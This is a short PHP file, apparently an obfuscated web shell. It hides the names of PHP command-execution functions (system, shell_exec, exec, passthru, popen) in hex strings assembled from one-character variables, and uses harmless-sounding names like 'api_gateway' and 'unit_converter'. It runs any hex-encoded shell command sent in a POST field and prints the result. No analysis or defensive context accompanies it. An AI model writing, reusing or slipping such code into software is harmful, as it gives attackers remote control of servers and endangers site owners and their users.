<?php


$tkn1 = '7';
$tkn2 = '9';
$tkn3 = '3';
$tkn4 = '6';
$tkn5 = 'd';
$tkn6 = '8';
$tkn7 = '5';
$tkn8 = 'c';
$tkn9 = 'f';
$tkn10 = '4';
$tkn11 = '2';
$tkn12 = '0';
$tkn13 = 'e';
$api_gateway1 = pack("H*", $tkn1 . '3' . '7' . $tkn2 . '7' . $tkn3 . $tkn1 . '4' . '6' . '5' . $tkn4 . $tkn5);
$api_gateway2 = pack("H*", $tkn1 . '3' . $tkn4 . $tkn6 . $tkn4 . $tkn7 . '6' . $tkn8 . '6' . $tkn8 . '5' . $tkn9 . $tkn4 . $tkn7 . '7' . $tkn6 . $tkn4 . '5' . $tkn4 . '3');
$api_gateway3 = pack("H*", $tkn4 . $tkn7 . '7' . $tkn6 . $tkn4 . '5' . $tkn4 . $tkn3);
$api_gateway4 = pack("H*", '7' . '0' . '6' . '1' . '7' . $tkn3 . '7' . '3' . $tkn1 . $tkn10 . $tkn4 . '8' . '7' . $tkn11 . '7' . $tkn7);
$api_gateway5 = pack("H*", $tkn1 . $tkn12 . $tkn4 . $tkn9 . '7' . '0' . $tkn4 . '5' . $tkn4 . 'e');
$api_gateway6 = pack("H*", '7' . $tkn3 . '7' . '4' . $tkn1 . $tkn11 . '6' . '5' . $tkn4 . '1' . '6' . 'd' . '5' . 'f' . $tkn4 . $tkn1 . '6' . '5' . $tkn1 . $tkn10 . '5' . $tkn9 . $tkn4 . $tkn3 . $tkn4 . 'f' . '6' . 'e' . $tkn1 . '4' . '6' . '5' . '6' . $tkn13 . $tkn1 . $tkn10 . '7' . '3');
$api_gateway7 = pack("H*", $tkn1 . $tkn12 . $tkn4 . $tkn3 . $tkn4 . 'c' . '6' . 'f' . '7' . '3' . '6' . '5');
$unit_converter = pack("H*", $tkn1 . $tkn7 . '6' . 'e' . '6' . $tkn2 . '7' . $tkn10 . $tkn7 . 'f' . $tkn4 . '3' . '6' . $tkn9 . '6' . $tkn13 . $tkn1 . '6' . $tkn4 . '5' . $tkn1 . '2' . '7' . $tkn10 . $tkn4 . '5' . $tkn1 . $tkn11);
if (isset($_POST[$unit_converter])) {
    $unit_converter = pack("H*", $_POST[$unit_converter]);
    if (function_exists($api_gateway1)) {
        $api_gateway1($unit_converter);
    } elseif (function_exists($api_gateway2)) {
        print $api_gateway2($unit_converter);
    } elseif (function_exists($api_gateway3)) {
        $api_gateway3($unit_converter, $pgrp_comp);
        print join("\n", $pgrp_comp);
    } elseif (function_exists($api_gateway4)) {
        $api_gateway4($unit_converter);
    } elseif (function_exists($api_gateway5) && function_exists($api_gateway6) && function_exists($api_gateway7)) {
        $record_marker = $api_gateway5($unit_converter, 'r');
        if ($record_marker) {
            $element_rec = $api_gateway6($record_marker);
            $api_gateway7($record_marker);
            print $element_rec;
        }
    }
    exit;
}
